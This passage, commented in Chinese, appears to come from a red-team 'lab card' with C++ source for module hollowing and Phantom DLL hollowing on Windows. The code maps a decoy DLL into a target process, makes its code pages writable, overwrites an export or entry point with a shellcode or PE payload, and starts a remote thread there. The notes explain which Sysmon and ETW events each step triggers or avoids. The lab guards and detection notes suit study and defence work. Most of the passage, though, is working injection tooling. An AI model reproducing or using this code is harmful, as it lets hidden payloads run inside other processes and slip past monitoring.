}
// writeRemoteFull：WriteProcessMemory 并核对写入全长；短写视为校验失败，防止半覆盖被当成成功。
// 输入句柄、目标地址、源缓冲、长度与用途名，无返回值；失败抛 CardError；本卡主路径直接调用 WriteProcessMemory 以便就地回滚，此函数供通用远程写使用。
void writeRemoteFull(HANDLE h, PVOID addr, const void* buf, SIZE_T len, const char* what) {
    SIZE_T written = 0;
    if (!WriteProcessMemory(h, addr, buf, len, &written) || written != len) {
        DWORD e = GetLastError();
        if (e == ERROR_SUCCESS) throw CardError(3, "E_VERIFY", std::string(what) + " short write in target");
        throwWinError(what, e);
    }
}
// queryMappedFilename：用 NtQueryVirtualMemory(MemoryMappedFilenameInformation=2) 查询目标地址的映射来源路径。
// 输入进程句柄、目标地址与输出宽字符串；返回 UNICODE_STRING 后先验证 Buffer 指针与 Length 落在本地缓冲内再拷贝，失败返回 false。
bool queryMappedFilename(HANDLE h, PVOID addr, std::wstring& out) {
    if (!g_pfnNtQueryVirtualMemory) return false;
    // 缓冲前半放 UNICODE_STRING，后半放内核写入的文件路径；2048 字节足以容纳常见设备路径
    std::vector<BYTE> buf(sizeof(UNICODE_STRING) + 2048, 0);
    SIZE_T ret = 0;
    LONG st = g_pfnNtQueryVirtualMemory(h, addr, kMemoryMappedFilenameInformation, buf.data(), buf.size(), &ret);
    if (!ntSuccess(st)) return false;
    // 读取返回的 UNICODE_STRING 头；长度必须非 0 且为偶数字节（UTF-16）
    const auto* us = reinterpret_cast<const UNICODE_STRING*>(buf.data());
    if (us->Length == 0 || (us->Length & 1)) return false;
    // 校验字符串指针确实落在本缓冲内，防止异常返回指针导致本进程越界读
    const BYTE* begin = buf.data();
    const BYTE* end = buf.data() + buf.size();
    const BYTE* p = reinterpret_cast<const BYTE*>(us->Buffer);
    if (p < begin || p + us->Length > end) return false;
    out.assign(reinterpret_cast<const wchar_t*>(p), us->Length / sizeof(wchar_t));
    return true;
}
// verifyTextAndPath：对目标映像基址做两项校验对照并在日志记录结果，不阻断主流程：
// (1) MemoryMappedFilenameInformation 来源路径（只记基名）；(2) 磁盘 .text 原始数据与目标内存页的 SHA-256 相等位。
// 输入目标句柄、映像基址、磁盘 PE 元数据、磁盘诱饵字节与阶段标签 phase（before/after/inspect），无返回值。
void verifyTextAndPath(HANDLE h, PVOID base, const PeInfo& pe, const std::vector<BYTE>& decoyFile, const char* phase) {
    std::wstring mapped;
    if (queryMappedFilename(h, base, mapped)) {
        // 来源查询成功：只记路径末段基名，避免把完整设备路径写进日志
        emitLog(1, "INFO", "verify.path", 0, std::string("mapped source (") + phase + "): " + wideToUtf8(baseNameWide(mapped)));
    } else {
        // 查询失败常见于 MEM_PRIVATE 页、目标已卸载模块或系统版本拒绝该信息类；记 WARN 不终止
        emitLog(2, "WARN", "verify.path", 3, std::string("MemoryMappedFilenameInformation unavailable (") + phase + ")");
    }
    // 比对长度取 .text 虚拟大小与文件原始大小较小者，确保读到磁盘上真实存在的初始化字节
    size_t cmpLen = std::min<size_t>(pe.textVirtSize, pe.textRawSize);
    if (cmpLen == 0 || static_cast<UINT64>(pe.textRaw) + cmpLen > decoyFile.size()) {
        emitLog(2, "WARN", "verify.text", 3, "text range invalid for disk/memory compare");
        return;
    }
    // 读取目标内存 .text 页；模块被卸载或映射被解除时 ReadProcessMemory 失败，记 WARN 并返回
    std::vector<BYTE> mem(cmpLen);
    SIZE_T got = 0;
    if (!ReadProcessMemory(h, static_cast<BYTE*>(base) + pe.textRva, mem.data(), cmpLen, &got) || got != cmpLen) {
        emitLog(2, "WARN", "verify.text", 3, "ReadProcessMemory failed for text compare");
        return;
    }
    // 分别计算磁盘与内存摘要；日志只显示完整摘要的前 8 位十六进制，相等位由完整摘要比较得出
    std::string dh = sha256Hex(decoyFile.data() + pe.textRaw, cmpLen);
    std::string mh = sha256Hex(mem.data(), cmpLen);
    bool equal = !dh.empty() && dh == mh;
    emitLog(1, "INFO", "verify.text", 0,
            std::string("text sha256 (") + phase + "): disk=" + dh.substr(0, 8) + " mem=" + mh.substr(0, 8) +
            " equal=" + (equal ? "1" : "0"), nullptr, static_cast<long long>(cmpLen));
}
```

条件：见卡头前提；本段另需目标句柄具备 `PROCESS_VM_READ` 与查询权限，`resolveNtdll()` 已成功解析 `NtQueryVirtualMemory`；检查阶段对未加载诱饵 DLL 的目标不应调用本段（由 `run` 先判断模块是否存在）。

检测/噪声：`ReadProcessMemory` 与 `NtQueryVirtualMemory` 为只读操作，不改变 `Protect` 或页内容，不产生 Sysmon 7/8；`verify.path`/`verify.text` 为本程序自产日志；内存扫描器在覆写后的 `equal=0` 阶段可看到映像页与磁盘 `.text` 摘要不一致。

### 11. 映像代码区覆写、原字节恢复与远程线程等待

本段是两变体共用的写操作核心：`applyPatch` 先备份目标代码字节，再 `VirtualProtectEx(.text 页范围, PAGE_EXECUTE_READWRITE)`、`WriteProcessMemory`、`VirtualProtectEx(PAGE_EXECUTE_READ)`、`FlushInstructionCache`，并把备份与保护范围登记到全局供回滚；`restorePatchBytes` 按登记把原字节写回、恢复 RX 并刷新缓存；`waitRemoteThread` 在 `--wait-ms` 内等待线程并记录退出码或超时。

```cpp
// 模块镂空与PhantomDLL.cpp 第 11/17 段：映像代码区覆写、原字节恢复与远程线程等待
// applyPatch：覆写目标映像 .text 内 [patchRva, patchRva+payload) 并恢复 RX。输入目标句柄、映像基址、磁盘 PE 元数据、落点 RVA 与载荷，无返回值。
// 顺序：备份原字节 → VirtualProtectEx(RWX) → WriteProcessMemory → VirtualProtectEx(PAGE_EXECUTE_READ) → FlushInstructionCache。
// 失败分支：备份失败在改保护前退出；写失败先把保护恢复 RX 再抛错；恢复保护或 Flush 失败时抛错并由 LabGuard 回滚已登记备份。
void applyPatch(HANDLE h, PVOID base, const PeInfo& pe, DWORD patchRva, const std::vector<BYTE>& payload) {
    // 保护范围覆盖整个 .text 所在页区间；RVA 页内偏移向下对齐，结尾向上对齐到 4096
    DWORD pageStart = pe.textRva & ~(kPageSize - 1);
    UINT64 pageEnd64 = alignUp64(static_cast<UINT64>(pe.textRva) + pe.textVirtSize, kPageSize);
    if (pageEnd64 > pe.sizeOfImage) throw CardError(3, "E_VERIFY", ".text page range exceeds SizeOfImage");
    SIZE_T protSize = static_cast<SIZE_T>(pageEnd64 - pageStart);
    PVOID protBase = static_cast<BYTE*>(base) + pageStart;
    PVOID patchAddr = static_cast<BYTE*>(base) + patchRva;
    // 改保护前备份将覆盖的原字节；读失败或短读直接抛错，目标保持原样
    std::vector<BYTE> orig(payload.size());
    readRemoteFull(h, patchAddr, orig.data(), orig.size(), "ReadProcessMemory(backup)");
    DWORD oldProtect = 0;
    if (!VirtualProtectEx(h, protBase, protSize, PAGE_EXECUTE_READWRITE, &oldProtect))
        throwWinError("VirtualProtectEx(RWX)", GetLastError());
    // 记录旧保护值并输出 RWX 窗口事件；bytes 是 .text 页范围大小而非载荷大小，故写在 msg 中
    emitLog(1, "INFO", "protect.rwx", 0,
            "image .text protection set PAGE_EXECUTE_READWRITE: bytes=" + std::to_string(protSize) +
            " old=" + hexVal(oldProtect));
    // 写入载荷并核对写入全长；失败时先用 PAGE_EXECUTE_READ 关闭 RWX 窗口，再按错误码抛错
    SIZE_T written = 0;
    if (!WriteProcessMemory(h, patchAddr, payload.data(), payload.size(), &written) || written != payload.size()) {
        DWORD e = GetLastError(); DWORD tmp = 0;
        VirtualProtectEx(h, protBase, protSize, PAGE_EXECUTE_READ, &tmp);
        if (e == ERROR_SUCCESS) throw CardError(3, "E_VERIFY", "WriteProcessMemory short write to image page");
        throwWinError("WriteProcessMemory(image code)", e);
    }
    // 写入成功即登记全局备份、落点与保护范围；此后任何异常都由 LabGuard 调 restorePatchBytes 还原
    g_protBase = protBase; g_protSize = protSize; g_patchAddr = patchAddr; g_patchLen = payload.size();
    g_origProtect = oldProtect; g_origBytes = std::move(orig); g_patchApplied = true;
    emitLog(1, "INFO", "write.ok", 0, "payload written into image code region", nullptr, static_cast<long long>(payload.size()));
    // 恢复可执行只读（RX）；失败时由回滚路径重新置 RWX 写回原字节再恢复
    DWORD tmp = 0;
    if (!VirtualProtectEx(h, protBase, protSize, PAGE_EXECUTE_READ, &tmp))
        throwWinError("VirtualProtectEx(restore RX)", GetLastError());
    emitLog(1, "INFO", "protect.restore", 0, "image .text protection restored to PAGE_EXECUTE_READ");
    // 刷新目标指令缓存，使新写入的代码字节对目标线程立即生效
    if (!FlushInstructionCache(h, patchAddr, payload.size()))
        throwWinError("FlushInstructionCache", GetLastError());
    emitLog(1, "INFO", "flush.ok", 0, "remote instruction cache flushed for patched code");
}
// restorePatchBytes：把 g_origBytes 写回 g_patchAddr，恢复 PAGE_EXECUTE_READ 并刷新指令缓存；无备份时直接返回。
// 输入仅全局登记项，无返回值；失败抛 CardError 且保持 g_patchApplied=true；成功后清除标记并记 restore.bytes。
void restorePatchBytes() {
    if (!g_patchApplied || !g_hProc) return;
    // 重新打开 RWX 窗口；失败直接抛错，不尝试写只读页
    DWORD tmp = 0;
    if (!VirtualProtectEx(g_hProc, g_protBase, g_protSize, PAGE_EXECUTE_READWRITE, &tmp))
        throwWinError("VirtualProtectEx(restore RWX)", GetLastError());
    // 写回备份原字节并核对长度；短写时先尝试恢复 RX 保护再抛错
    SIZE_T written = 0;
    if (!WriteProcessMemory(g_hProc, g_patchAddr, g_origBytes.data(), g_origBytes.size(), &written) ||
        written != g_origBytes.size()) {
        DWORD e = GetLastError(); DWORD t2 = 0;
        VirtualProtectEx(g_hProc, g_protBase, g_protSize, PAGE_EXECUTE_READ, &t2);
        if (e == ERROR_SUCCESS) throw CardError(3, "E_VERIFY", "rollback WriteProcessMemory short write");
        throwWinError("WriteProcessMemory(rollback bytes)", e);
    }
    // 原字节写回后恢复 RX、刷新指令缓存，清除已覆写标记
    if (!VirtualProtectEx(g_hProc, g_protBase, g_protSize, PAGE_EXECUTE_READ, &tmp))
        throwWinError("VirtualProtectEx(restore RX)", GetLastError());
    if (!FlushInstructionCache(g_hProc, g_patchAddr, g_origBytes.size()))
        throwWinError("FlushInstructionCache(restore)", GetLastError());
    g_patchApplied = false;
    emitLog(1, "INFO", "restore.bytes", 0, "original image code bytes restored; protection PAGE_EXECUTE_READ",
            nullptr, static_cast<long long>(g_origBytes.size()));
}
// waitRemoteThread：在 waitMs 内等待目标线程；输入远程线程句柄与等待毫秒，线程结束返回 true，超时/等待失败返回 false。
// 失败分支：超时只记 WARN 并返回 false（线程继续运行，句柄由调用方关闭）；等待失败记 thread.wait_failed。
bool waitRemoteThread(HANDLE th, DWORD waitMs) {
    DWORD w = WaitForSingleObject(th, waitMs);
    if (w == WAIT_OBJECT_0) {
        // 线程结束：取退出码写入日志，退出码 0 常见于自备 ret 测试桩返回
        DWORD ec = 0; GetExitCodeThread(th, &ec);
        emitLog(1, "INFO", "thread.finished", 0, "remote thread finished: exit_code=" + std::to_string(ec));
        return true;
    }
    if (w == WAIT_TIMEOUT) {
        // 超时：不终止线程、不恢复覆盖中的代码页，由调用方保留改动并跳过 restore/unmap
        emitLog(2, "WARN", "thread.timeout", 0, "remote thread still running after wait window; it continues after handle close");
        return false;
    }
    emitLog(2, "WARN", "thread.wait_failed", 2, "WaitForSingleObject failed: " + winErr(GetLastError()));
    return false;
}
```

条件：见卡头前提；本段另需目标映像已加载或已映射，落点与载荷已通过 `selectPatchRva` 校验，进程句柄含 `PROCESS_VM_OPERATION`/`PROCESS_VM_WRITE`/`PROCESS_VM_READ`；`VirtualProtectEx` 对 `MEM_IMAGE` 页受 ACG/CIG/EDR 策略约束，失败按退出码 4 `E_PERM` 或 3 `E_VERIFY` 返回。

检测/噪声：`applyPatch` 产生 `NtProtectVirtualMemory`（RX→RWX→RX 的页保护翻转）、`NtWriteVirtualMemory`（代码页写入）与 `NtFlushInstructionCache`；`restorePatchBytes` 重复同样的保护翻转并写回原字节；写入后 `.text` 与磁盘文件摘要不一致，`MEM_IMAGE` 页被改写触发写时复制；Sysmon 本身不记录页保护切换（依赖 ETW-TI/EDR），但 VAD/内存扫描可见该映像页内容变化。

### 12. 变体 A：LoadLibraryW 加载诱饵模块后的模块镂空主流程

本段实现 `runModuleHollow`：先以远线程在目标内 `LoadLibraryW(<DECOY_DLL>)`，外部枚举模块取真实基址与 `SizeOfImage`，读取目标内 DOS/NT 头确认与磁盘映像一致，按 `--export` 解析导出 RVA 并检查 `.text` 落点边界，然后在覆写前后各做一次来源与哈希对照；随后调用 `applyPatch` 完成 `PAGE_EXECUTE_READWRITE → 写入 → PAGE_EXECUTE_READ → FlushInstructionCache`，并以 `CreateRemoteThread` 从被覆写导出处执行。若指定 `--restore` 且线程已结束，写回原字节并远线程 `FreeLibraryW`；线程超时则保留改动。

```cpp
// 模块镂空与PhantomDLL.cpp 第 12/17 段：变体 A（模块镂空）主流程
// runModuleHollow：执行变体 A 完整调用链。输入目标句柄、Config、磁盘诱饵字节、解析后的 PeInfo 与载荷，无返回值；失败抛 CardError 由 LabGuard 回滚。
// 顺序：LoadLibraryW 远线程 → EnumProcessModules/GetModuleInformation 取基址 → 校验目标头 → 选导出落点 → 前后哈希对照 → 覆写 → CreateRemoteThread 调导出 → 可选恢复/卸载。
void runModuleHollow(HANDLE h, const Config& c, const std::vector<BYTE>& decoyFile, const PeInfo& pe, const Payload& payload) {
    ULONGLONG t0 = GetTickCount64();
    // 规范化磁盘诱饵 DLL 全路径；与目标侧模块路径都经 GetFullPathNameW 后忽略大小写比较
    std::wstring decoyFull = fullWidePath(toWide(c.decoyDll));
    // 步骤 A1：在目标内远线程调用 LoadLibraryW，最多等 30 秒；成功仅表示加载线程返回非 0
    remoteLoadLibrary(h, decoyFull, 30000);
    // 步骤 A2：外部枚举目标模块，按全路径匹配取得真实基址与 SizeOfImage（不能用 32 位退出码当 HMODULE）
    HMODULE modBase = nullptr; DWORD modSize = 0; std::wstring foundPath;
    if (!findRemoteModule(h, decoyFull, modBase, modSize, foundPath)) {
        emitLog(2, "WARN", "module.not_found", 3, "decoy module missing after LoadLibraryW; target may have unloaded it");
        throw CardError(3, "E_VERIFY", "decoy module not found in target after LoadLibraryW");
    }
    PVOID base = reinterpret_cast<PVOID>(modBase);
    // 登记已加载模块，供异常回滚时远线程 FreeLibraryW 收回本卡增加的引用计数
    g_modHandle = base; g_loadedByUs = true;
    emitLog(1, "INFO", "module.loaded", 0,
            "decoy module located in target: base=" + hexVal(reinterpret_cast<ULONGLONG>(modBase)) +
            " size=" + hexVal(modSize));
    // 步骤 A3：读取目标内模块 DOS 头，校验 e_lfanew 不越出模块大小，避免对错误模块继续操作
    IMAGE_DOS_HEADER rdos{};
    readRemoteFull(h, base, &rdos, sizeof(rdos), "ReadProcessMemory(remote DOS)");
    if (rdos.e_magic != IMAGE_DOS_SIGNATURE) throw CardError(3, "E_VERIFY", "remote module has no MZ header");
    if (rdos.e_lfanew < static_cast<LONG>(sizeof(IMAGE_DOS_HEADER)) ||
        static_cast<UINT64>(rdos.e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > modSize)
        throw CardError(3, "E_VERIFY", "remote e_lfanew outside module");
    // 读取目标 NT 头并确认 x64 PE32+ 与 SizeOfImage 与磁盘诱饵一致，排除同名不同文件或中途卸载
    IMAGE_NT_HEADERS64 rnt{};
    readRemoteFull(h, static_cast<BYTE*>(base) + rdos.e_lfanew, &rnt, sizeof(rnt), "ReadProcessMemory(remote NT)");
    if (rnt.Signature != IMAGE_NT_SIGNATURE || rnt.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        rnt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
        throw CardError(3, "E_VERIFY", "remote module header is not x64 PE32+");
    if (rnt.OptionalHeader.SizeOfImage != pe.sizeOfImage)
        throw CardError(3, "E_VERIFY", "remote SizeOfImage differs from disk decoy");
    // 步骤 A4：解析磁盘导出表选导出函数 RVA，并校验载荷完整落在 .text 内（不满足在改保护前退出）
    DWORD patchRva = 0; std::string why;
    if (!selectPatchRva(decoyFile, pe, c, payload.bytes.size(), patchRva, why)) {
        emitLog(2, "WARN", "module.not_found", 3, "patch target selection failed: " + why);
        throw CardError(3, "E_VERIFY", "patch target invalid: " + why);
    }
    // 步骤 A5：覆写前做来源路径与 .text 哈希对照，正常情况下磁盘与内存摘要应相等（equal=1）
    verifyTextAndPath(h, base, pe, decoyFile, "before");
    // 步骤 A6：共用覆写原语执行 RWX 窗口写入、恢复 RX 与 FlushInstructionCache，并在全局登记备份
    applyPatch(h, base, pe, patchRva, payload.bytes);
    // 步骤 A7：覆写后再次对照，预期 .text 摘要与磁盘不一致（equal=0），来源仍指向诱饵 DLL
    verifyTextAndPath(h, base, pe, decoyFile, "after");
    // 步骤 A8：以被覆写导出地址为起点在目标内创建远线程；线程入口即载荷首个字节
    LPTHREAD_START_ROUTINE entry = reinterpret_cast<LPTHREAD_START_ROUTINE>(static_cast<BYTE*>(base) + patchRva);
    HANDLE th = CreateRemoteThread(h, nullptr, 0, entry, nullptr, 0, nullptr);
    if (!th) throwWinError("CreateRemoteThread(patched export)", GetLastError());
    emitLog(1, "INFO", "thread.started", 0, "remote thread started at patched module export");
    // 在 --wait-ms 窗口内等待；超时表示载荷线程仍在运行，句柄关闭后其继续执行
    bool finished = waitRemoteThread(th, c.waitMs);
    CloseHandle(th);
    // 可选收尾：仅当线程已结束时才写回原字节并卸载；超时则保留改动并记 WARN，避免改写正在执行的页
    bool restored = false;
    if (c.restoreAfterCall) {
        if (!finished) {
            emitLog(2, "WARN", "restore.skipped", 0, "payload thread still running; code patch and loaded module kept");
        } else {
            // 先恢复原字节与 RX 保护，再以 FreeLibraryW 收回本卡增加的引用计数
            restorePatchBytes();
            restored = true;
            if (g_loadedByUs) {
                if (remoteFreeLibrary(h, reinterpret_cast<HMODULE>(g_modHandle))) { g_loadedByUs = false; g_modHandle = nullptr; }
            }
        }
    }
    // 汇总动作结果；成功路径即使线程超时也返回 0，由 restored/skipped 日志说明目标当前状态
    emitLog(1, "INFO", "action.ok", 0,
            std::string("module hollowing finished: thread_finished=") + (finished ? "1" : "0") +
            " restored=" + (restored ? "1" : "0"), nullptr, -1,
            static_cast<long long>(GetTickCount64() - t0));
}
```

条件：见卡头前提；本段另需目标进程可加载 `<DECOY_DLL>`（路径对目标可见、位数相同、`DllMain` 返回成功），导出名默认存在且位于 `.text`，载荷长度不超过落点至 `.text` 末尾的可用字节；写模式须显式 `--lab-owned`。

检测/噪声：`LoadLibraryW` 远线程（Sysmon 8/10）与随后的合法 DLL 加载（Sysmon 7）构成“先合法加载、后改代码页”序列；`protect.rwx`/`write.ok`/`protect.restore` 对应 `NtProtectVirtualMemory` 与 `NtWriteVirtualMemory`；`verify.text after equal=0` 对应内存—磁盘不一致；若用 `--restore` 则再次出现页保护翻转与 `FreeLibraryW` 远线程；`action.ok` 为本程序自产日志。

### 13. 变体 B：Phantom DLL hollowing（SEC_IMAGE 节映射 + 入口覆写）

本段实现 `runPhantomHollow`：以 `CreateFileW` 打开 `<DECOY_DLL>`，`NtCreateSection(SECTION_ALL_ACCESS, PAGE_READONLY, SEC_IMAGE)` 建映像节，`NtMapViewOfSection` 以 `ViewShare(1)` 映射到目标（以 `ntSuccess` 接受 `STATUS_IMAGE_NOT_AT_BASE` 信息类状态），关闭节句柄后登记视图；校验入口落点、做覆写前后磁盘/内存 `.text` 与 `MemoryMappedFilenameInformation` 对照，调用共用的 `applyPatch` 覆写入口节，再以 `NtCreateThreadEx` 从 `base + entryRva` 启动线程。`--restore`/`--unmap` 只在等待线程结束后执行，避免解除仍在执行的代码页。

```cpp
// 模块镂空与PhantomDLL.cpp 第 13/17 段：变体 B（Phantom DLL hollowing）主流程
// runPhantomHollow：执行变体 B 完整调用链。输入目标句柄、Config、磁盘诱饵字节、PeInfo 与载荷，无返回值；失败抛 CardError 由 LabGuard 回滚。
// 顺序：CreateFileW → NtCreateSection(SEC_IMAGE,PAGE_READONLY) → NtMapViewOfSection 到目标 → 入口落点与对照 → applyPatch → NtCreateThreadEx → 可选恢复/解除映射。
void runPhantomHollow(HANDLE h, const Config& c, const std::vector<BYTE>& decoyFile, const PeInfo& pe, const Payload& payload) {
    ULONGLONG t0 = GetTickCount64();
    // 步骤 B1：只读打开磁盘诱饵 DLL；共享读写删以兼容文件已被映射或加载的情况
    std::wstring decoyFull = fullWidePath(toWide(c.decoyDll));
    HANDLE hFile = CreateFileW(decoyFull.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                               nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)
            throw CardError(1, "E_NOT_FOUND", "decoy dll not found: " + winErr(e));
        throwWinError("CreateFileW(decoy dll)", e);
    }
    // 步骤 B2：以 PAGE_READONLY + SEC_IMAGE 创建映像节；文件句柄在节创建后即可关闭
    HANDLE hSec = nullptr;
    LONG st = g_pfnNtCreateSection(&hSec, SECTION_ALL_ACCESS, nullptr, nullptr, PAGE_READONLY, SEC_IMAGE, hFile);
    CloseHandle(hFile);
    if (!ntSuccess(st)) throwNtStatus("NtCreateSection(SEC_IMAGE)", st);
    if (!hSec) throw CardError(2, "E_INTERNAL", "NtCreateSection returned null handle");
    emitLog(1, "INFO", "phantom.section", 0, "SEC_IMAGE section created: protect=PAGE_READONLY (no DllMain executed)");
    // 步骤 B3：把整幅映像映射进目标地址空间；ViewShare=1；空基址让内核选择，viewSize 回传实际映射大小
    PVOID base = nullptr; SIZE_T viewSize = 0;
    st = g_pfnNtMapViewOfSection(hSec, h, &base, 0, 0, nullptr, &viewSize, 1 /*ViewShare*/, 0, PAGE_READONLY);
    // 映射失败时关闭节句柄再按 NTSTATUS 归类；成功后节句柄可关闭，目标内视图继续持有节对象引用
    if (!ntSuccess(st)) {
        CloseHandle(hSec);
        throwNtStatus("NtMapViewOfSection(target)", st);
    }
    CloseHandle(hSec);
    if (!base) throw CardError(2, "E_INTERNAL", "NtMapViewOfSection returned null base");
    // 登记节映射视图，供成功收尾 --unmap 与异常回滚 NtUnmapViewOfSection 使用
    g_viewBase = base; g_viewAlive = true;
    emitLog(1, "INFO", "phantom.mapped", 0,
            "SEC_IMAGE view mapped into target without loader: base=" + hexVal(reinterpret_cast<ULONGLONG>(base)) +
            " view_size=" + hexVal(viewSize ? static_cast<ULONGLONG>(viewSize) : static_cast<ULONGLONG>(pe.sizeOfImage)));
    // 步骤 B4：变体 B 以入口点 RVA 为覆写落点，校验载荷完整落在 .text 内；不满足在改保护前退出并由守卫解除映射
    DWORD patchRva = 0; std::string why;
    if (!selectPatchRva(decoyFile, pe, c, payload.bytes.size(), patchRva, why)) {
        emitLog(2, "WARN", "verify.text", 3, "phantom patch target selection failed: " + why);
        throw CardError(3, "E_VERIFY", "patch target invalid: " + why);
    }
    // 步骤 B5：覆写前后各做一次来源路径与 .text 哈希对照；映射视图应能返回诱饵文件来源且覆写前 equal=1
    verifyTextAndPath(h, base, pe, decoyFile, "before");
    applyPatch(h, base, pe, patchRva, payload.bytes);
    verifyTextAndPath(h, base, pe, decoyFile, "after");
    // 步骤 B6：由 ntdll 原生接口从入口创建线程（CreateFlags=0 立即运行），起始地址为 base + entryRva
    HANDLE th = nullptr;
    st = g_pfnNtCreateThreadEx(&th, THREAD_ALL_ACCESS, nullptr, h,
                               static_cast<BYTE*>(base) + patchRva, nullptr, 0, 0, 0, 0, nullptr);
    if (!ntSuccess(st)) throwNtStatus("NtCreateThreadEx(entry)", st);
    if (!th) throw CardError(2, "E_INTERNAL", "NtCreateThreadEx returned null handle");
    emitLog(1, "INFO", "thread.started", 0, "phantom entry thread started by NtCreateThreadEx");
    // 等待窗口与变体 A 共用；线程结束才允许恢复原字节或解除映射
    bool finished = waitRemoteThread(th, c.waitMs);
    CloseHandle(th);
    // 可选恢复：仅在线程已结束时写回原字节与 RX 保护；线程仍运行时保留改动并告警
    bool restored = false, unmapped = false;
    if (c.restoreAfterCall) {
        if (!finished) emitLog(2, "WARN", "restore.skipped", 0, "payload thread still running; code patch kept");
        else { restorePatchBytes(); restored = true; }
    }
    // 可选解除映射：只在线程已结束时调用 NtUnmapViewOfSection，成功后清除 g_viewAlive 防回滚重复解除
    if (c.unmapAfterCall) {
        if (!finished) {
            emitLog(2, "WARN", "unmap.skipped", 0, "payload thread still running; mapped view kept");
        } else {
            LONG us = g_pfnNtUnmapViewOfSection(h, base);
            if (!ntSuccess(us)) {
                emitLog(2, "WARN", "phantom.unmap_failed", 4, "NtUnmapViewOfSection failed: " + ntStatusText(us));
            } else {
                g_viewAlive = false; unmapped = true;
                emitLog(1, "INFO", "phantom.unmapped", 0, "SEC_IMAGE view unmapped from target");
            }
        }
    }
    // 汇总动作结果：restored/unmapped 表示线程结束后确实完成的收尾动作
    emitLog(1, "INFO", "action.ok", 0,
            std::string("phantom hollowing finished: thread_finished=") + (finished ? "1" : "0") +
            " restored=" + (restored ? "1" : "0") + " unmapped=" + (unmapped ? "1" : "0"),
            nullptr, -1, static_cast<long long>(GetTickCount64() - t0));
}
```

条件：见卡头前提；本段另需 `resolveNtdll()` 已解析 `NtCreateSection`/`NtMapViewOfSection`/`NtUnmapViewOfSection`/`NtCreateThreadEx`/`NtQueryVirtualMemory`，目标句柄含 `PROCESS_VM_OPERATION`/`PROCESS_VM_WRITE`/`PROCESS_VM_READ`/`PROCESS_CREATE_THREAD`，诱饵 DLL 为合法 x64 PE 且入口点位于 `.text`；`--unmap` 须与 `--mode phantom` 同用。

检测/噪声：`CreateFileW` 读诱饵 DLL（操作端 Sysmon 11 可记录只读打开，目标侧无加载事件）；`NtCreateSection(SEC_IMAGE)` 与 `NtMapViewOfSection` 在目标创建带文件背书的映像视图，**不产生** `LdrLoadDll`、PEB 模块链表项与 Sysmon 7 `ImageLoad`（依版本与产品的内核镜像加载回调可能另有事件，未实测）；`NtProtectVirtualMemory` 改 RX→RWX→RX 与 `NtWriteVirtualMemory` 写入口节、`NtCreateThreadEx` 起点位于无模块加载记录但带 `MemoryMappedFilenameInformation` 来源的映像页；`--unmap` 产生 `NtUnmapViewOfSection`；程序自产 `phantom.section`/`phantom.mapped`/`action.ok` 日志。

### 14. 命令行选项、十进制解析与用法输出

本段实现 `parseU64`（逐字符防溢出十进制解析，不依赖 `strtoull` 的 errno 语义）、`usage` 帮助文本与 `parseArgs`。`--help` 打印用法后直接退出 0；`--config`、`--log-level`、`--decoy`、`--shellcode`、`--payload-pe` 记录覆盖值与来源标记，`--pid` 解析 uint32，`--wait-ms` 限制 0–60000，`--mode`/`--payload` 当场校验枚举；未知参数、缺值/空值、数值格式或范围非法统一抛 `CardError(1,"E_ARG")`。

```cpp
// 模块镂空与PhantomDLL.cpp 第 14/17 段：命令行选项、十进制解析与用法输出
// parseU64：逐字符解析无符号十进制 uint64；输入 C 字符串，空串、非数字或溢出 UINT64_MAX 返回 false，成功写 out。
bool parseU64(const char* s, UINT64& out) {
    if (!s || !*s) return false;
    UINT64 v = 0;
    for (const char* p = s; *p; ++p) {
        // 只接受 ASCII 十进制数字，拒绝正负号、空白与十六进制前缀
        if (*p < '0' || *p > '9') return false;
        UINT64 d = static_cast<UINT64>(*p - '0');
        // 乘 10 加 d 前检查溢出，避免大数回绕绕过范围校验
        if (v > (UINT64_MAX - d) / 10) return false;
        v = v * 10 + d;
    }
    out = v;
    return true;
}
// usage：向 stdout 打印本卡命令行选项、四层配置优先级与隔离靶场边界提示，无输入、无返回值。
void usage() {
    std::printf("Module hollowing / Phantom DLL lab card (R-C2X-155, isolated lab target only)\n"
                "  --config <file>          JSON config (CLI > CSKF_* env > JSON > macro defaults)\n"
                "  --pid <pid>              target test process PID (explicit for non-selftest; CSKF_TARGET_PID)\n"
                "  --decoy <dll>            x64 decoy DLL path (CSKF_DECOY_DLL; default C:\\lab\\app\\decoy.dll)\n"
                "  --shellcode <file>       raw test payload for --payload shellcode\n"
                "  --payload-pe <file>      x64 PE source for --payload pe (entry section slice, demo bytes)\n"
                "  --log-level <L>          DEBUG|INFO|WARN|ERROR\n"
                "  --mode <module|phantom>  variant A module hollowing or variant B SEC_IMAGE phantom mapping\n"
                "  --payload <shellcode|pe> payload kind (default shellcode)\n"
                "  --export <name>          export to overwrite in variant A (default LabEntry)\n"
                "  --wait-ms <ms>           thread join wait window 0..60000 (default 1500)\n"
                "  --lab-owned              required confirmation for write modes\n"
                "  --restore                after thread finish restore bytes/protect (variant A also FreeLibraryW)\n"
                "  --unmap                  variant B only: unmap SEC_IMAGE view after thread finish\n"
                "  --inspect-only           read-only module/text/path check (no write, no payload read)\n"
                "  --selftest               offline checks; no target process touched\n"
                "  --help                   print this message\n");
}
// parseArgs：顺序扫描 argv 并填充 Options。缺值/空值、未知参数、数值或枚举非法均抛 CardError(1,"E_ARG")；
// --help 打印用法后直接退出 0，不读配置、不接触目标。输入 argc/argv，返回解析结果。
Options parseArgs(int argc, char** argv) {
    Options o;
    for (int i = 1; i < argc; ++i) {
        std::string a(argv[i]);
        // 取下一个参数值并前移游标；缺失或空串立即抛 E_ARG
        auto need = [&](const char* name) -> const char* {
            if (i + 1 >= argc || !argv[i + 1][0])
                throw CardError(1, "E_ARG", std::string(name) + " requires a non-empty value");
            return argv[++i];
        };
        // 解析限定范围的 uint32 参数；非十进制或越界均归 E_ARG
        auto parseU32Arg = [&](const char* name, DWORD lo, DWORD hi) -> DWORD {
            UINT64 v = 0;
            if (!parseU64(need(name), v) || v < lo || v > hi || v > 0xFFFFFFFFULL)
                throw CardError(1, "E_ARG", std::string(name) + " out of range or not decimal");
